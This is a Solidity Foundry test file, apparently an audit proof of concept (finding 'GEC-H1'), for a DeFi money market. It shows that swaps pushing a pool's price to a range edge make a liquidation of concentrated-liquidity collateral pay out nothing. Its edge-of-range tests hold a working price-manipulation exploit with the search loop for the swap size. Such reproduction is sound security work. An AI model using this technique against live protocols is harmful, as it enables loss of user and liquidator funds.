// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.21;

import { MoneyMarketTest } from "../foundry/moneyMarket/main.sol";
import { DexKey } from "../../contracts/protocols/dexV2/dexTypes/common/d3d4common/structs.sol";
import { TickMath as TM } from "lib/v3-core/contracts/libraries/TickMath.sol";
import "forge-std/console2.sol";
import { DexV2D3D4CommonSlotsLink as DSL } from "../../contracts/libraries/dexV2D3D4CommonSlotsLink.sol";
import { BigMathMinified as BM } from "../../contracts/libraries/bigMathMinified.sol";

/// GEC-H1: D3-collateral liquidation sized at the current pool price with zero minimums.
/// When the pool price sits just inside a range edge, one side is dust; the DEX burns
/// min(implied liquidities) ~ 0, so the liquidator repays debt and receives ~nothing.
contract GEC_H1 is MoneyMarketTest {
    uint256 constant PAYBACK = 1000e6; // 1000 USDC

    struct R {
        uint256 bobUsdcBefore;
        uint256 bobEthBefore;
        uint256 paid;
        uint256 got0;
        uint256 got1;
        uint256 gotValueUsd; // 1e6 (USDC units)
    }

    function _setupVictim() internal returns (D3D4TestVars memory vars) {
        vars = _setupD3Pool();
        (vars.nftId, vars.positionIndex) =
            _depositD3Position(vars.dexKey, vars.positionTickLower, vars.positionTickUpper, 4000e6, 1 ether);
        moneyMarket.operate(vars.nftId, 0, abi.encode(2, 2, uint256(6000e6), address(this)));
    }

    function _liq(D3D4TestVars memory vars) internal returns (R memory r) {
        deal(address(USDC), bob, 100_000e6);
        r.bobUsdcBefore = USDC.balanceOf(bob);
        r.bobEthBefore = bob.balance;
        bytes memory w = _liquidateNormalBorrow(vars.nftId, 2, 1, PAYBACK);
        (r.got0, r.got1) = abi.decode(w, (uint256, uint256));
        r.paid = PAYBACK;
        uint256 ethPrice = 3000e18; // oracle ETH price set by every test before liquidation
        r.gotValueUsd = r.got0 + (r.got1 * ethPrice) / 1e30; // USD in 1e6
        console2.log("liquidator paid USDC (1e6):", r.paid);
        console2.log("liquidator got token0 USDC:", r.got0);
        console2.log("liquidator got token1 ETH wei:", r.got1);
        console2.log("received value USD (1e6):", r.gotValueUsd);
    }

    /// Control: mid-range price, liquidator receives >= paid value.
    function test_GEC_H1_control_midRange() public {
        D3D4TestVars memory vars = _setupVictim();
        _changeOraclePrice(NATIVE_TOKEN_ADDRESS, 3000e18);
        R memory r = _liq(vars);
        assertGe(r.gotValueUsd * 1000, r.paid * 999, "control: liquidator receives ~the payback value (0.1% rounding)");
    }

    /// Exploit: third party pushes the pool price to just inside the upper tick before liquidation.
    function test_GEC_H1_edgeOfRange() public {
        D3D4TestVars memory vars = _setupVictim();
        _changeOraclePrice(NATIVE_TOKEN_ADDRESS, 3000e18);

        // Search for an ETH->USDC swap size (raising the price toward the upper tick) that keeps the
        // price in range while leaving token0 as dust. Use snapshots so failed sizes don't stick.
        uint256 lo = 0;
        uint256 hi = 2 ether;
        uint256 best;
        for (uint256 i = 0; i < 60; i++) {
            uint256 mid = (lo + hi) / 2;
            uint256 snap = vm.snapshot();
            bool ok = _trySwap(vars.dexKey, mid);
            bool inRange = ok && _inRangeBelowUpper(vars.dexKey, vars.positionTickUpper);
            vm.revertTo(snap);
            if (inRange) { best = mid; lo = mid; } else { hi = mid; }
            if (hi - lo <= 1) break;
        }
        console2.log("swap ETH in (wei) to reach edge:", best);
        require(best > 0, "could not reach the in-range edge window via swaps");
        _swapInPool(vars.dexKey, best, false);
        uint256 sp = _poolSqrtPrice(vars.dexKey);
        uint256 su = uint256(TM.getSqrtRatioAtTick(vars.positionTickUpper));
        console2.log("stored sqrtPrice:", sp);
        console2.log("sqrtRatio(tU):  ", su);
        assertLt(sp, su, "price strictly inside range (below upper tick)");

        R memory r = _liq(vars);
        // Second control: at the UPPER edge the dust side is token0 (USDC) and the liquidator is still paid
        // in token1 (ETH) at full value. The loss is specific to the lower edge (see test_GEC_H1_lowerEdge).
        assertGe(r.gotValueUsd * 1000, r.paid * 999, "upper edge: liquidator still receives ~the payback value");
    }

    /// Lower edge: 18-decimal token1 (ETH) becomes the dust side. Push price down with USDC->ETH swaps
    /// to the smallest stored sqrtPrice still >= sqrtRatio(tL).
    function test_GEC_H1_lowerEdge() public {
        D3D4TestVars memory vars = _setupVictim();
        _changeOraclePrice(NATIVE_TOKEN_ADDRESS, 3000e18);
        uint256 sl = uint256(TM.getSqrtRatioAtTick(vars.positionTickLower));

        uint256 lo = 0;
        uint256 hi = 10_000e6;
        uint256 best;
        for (uint256 i = 0; i < 80; i++) {
            uint256 mid = (lo + hi) / 2;
            uint256 snap = vm.snapshot();
            bool ok = _trySwap0To1(vars.dexKey, mid);
            bool inRange = ok && _poolSqrtPrice(vars.dexKey) >= sl;
            vm.revertTo(snap);
            if (inRange) { best = mid; lo = mid; } else { hi = mid; }
            if (hi - lo <= 1) break;
        }
        console2.log("swap USDC in (1e6) to reach lower edge:", best);
        require(best > 0, "could not reach the lower in-range edge window via swaps");
        _swapInPool(vars.dexKey, best, true);
        uint256 sp = _poolSqrtPrice(vars.dexKey);
        console2.log("stored sqrtPrice:", sp);
        console2.log("sqrtRatio(tL):  ", sl);
        assertGe(sp, sl, "price inside range (at/above lower tick)");

        R memory r = _liq(vars);
        // IMPACT: liquidator paid 1000 USDC of the victim's debt, received < 50% of that value, no revert
        assertLt(r.gotValueUsd * 2, r.paid, "liquidator received < 50% of payback value");
        assertEq(r.got0 + r.got1, 0, "liquidator received nothing at all");
    }

    function _trySwap0To1(DexKey memory k, uint256 amt) internal returns (bool ok) {
        if (amt == 0) return true;
        try this.extSwap0To1(k, amt) { ok = true; } catch { ok = false; }
    }

    function extSwap0To1(DexKey memory k, uint256 amt) external {
        require(msg.sender == address(this));
        _swapInPool(k, amt, true);
    }

    function _trySwap(DexKey memory k, uint256 amt) internal returns (bool ok) {
        if (amt == 0) return true;
        try this.extSwap(k, amt) { ok = true; } catch { ok = false; }
    }

    function extSwap(DexKey memory k, uint256 amt) external {
        require(msg.sender == address(this));
        _swapInPool(k, amt, false);
    }

    /// Stored pool sqrtPrice, decoded exactly as MoneyMarket._getD3SupplyAmounts does (AT_POOL_PRICE path).
    function _poolSqrtPrice(DexKey memory k) internal view returns (uint256) {
        uint256 dexVars = uint256(dexV2.readFromStorage(
            DSL.calculateDoubleMappingStorageSlot(DSL.DEX_V2_VARIABLES_SLOT, bytes32(uint256(3)), keccak256(abi.encode(k)))
        ));
        return BM.fromBigNumber((dexVars >> DSL.BITS_DEX_V2_VARIABLES_CURRENT_SQRT_PRICE) & ((1 << 72) - 1), 8, 0xFF);
    }

    function _inRangeBelowUpper(DexKey memory k, int24 tU) internal view returns (bool) {
        return _poolSqrtPrice(k) < uint256(TM.getSqrtRatioAtTick(tU));
    }

    /// Diagnostic sweep: for each ETH->USDC swap size, liquidate (in a snapshot) and log the outcome.
    function test_GEC_H1_sweep() public {
        D3D4TestVars memory vars = _setupVictim();
        _changeOraclePrice(NATIVE_TOKEN_ADDRESS, 3000e18);
        uint256[8] memory sizes = [uint256(0.05 ether), 0.1 ether, 0.2 ether, 0.4 ether, 0.6 ether, 0.8 ether, 1 ether, 1.5 ether];
        for (uint256 i = 0; i < sizes.length; i++) {
            uint256 snap = vm.snapshot();
            bool swapOk = _trySwap(vars.dexKey, sizes[i]);
            console2.log("swap ETH wei:", sizes[i], "ok:", swapOk ? 1 : 0);
            if (swapOk) {
                try this.extLiq(vars.nftId) returns (uint256 g0, uint256 g1) {
                    console2.log("  got USDC:", g0, "got ETH wei:", g1);
                } catch (bytes memory err) {
                    console2.log("  liquidate reverted");
                    console2.logBytes(err);
                }
            }
            vm.revertTo(snap);
        }
    }

    function extLiq(uint256 nftId) external returns (uint256 g0, uint256 g1) {
        require(msg.sender == address(this));
        bytes memory w = _liquidateNormalBorrow(nftId, 2, 1, PAYBACK);
        (g0, g1) = abi.decode(w, (uint256, uint256));
    }
}
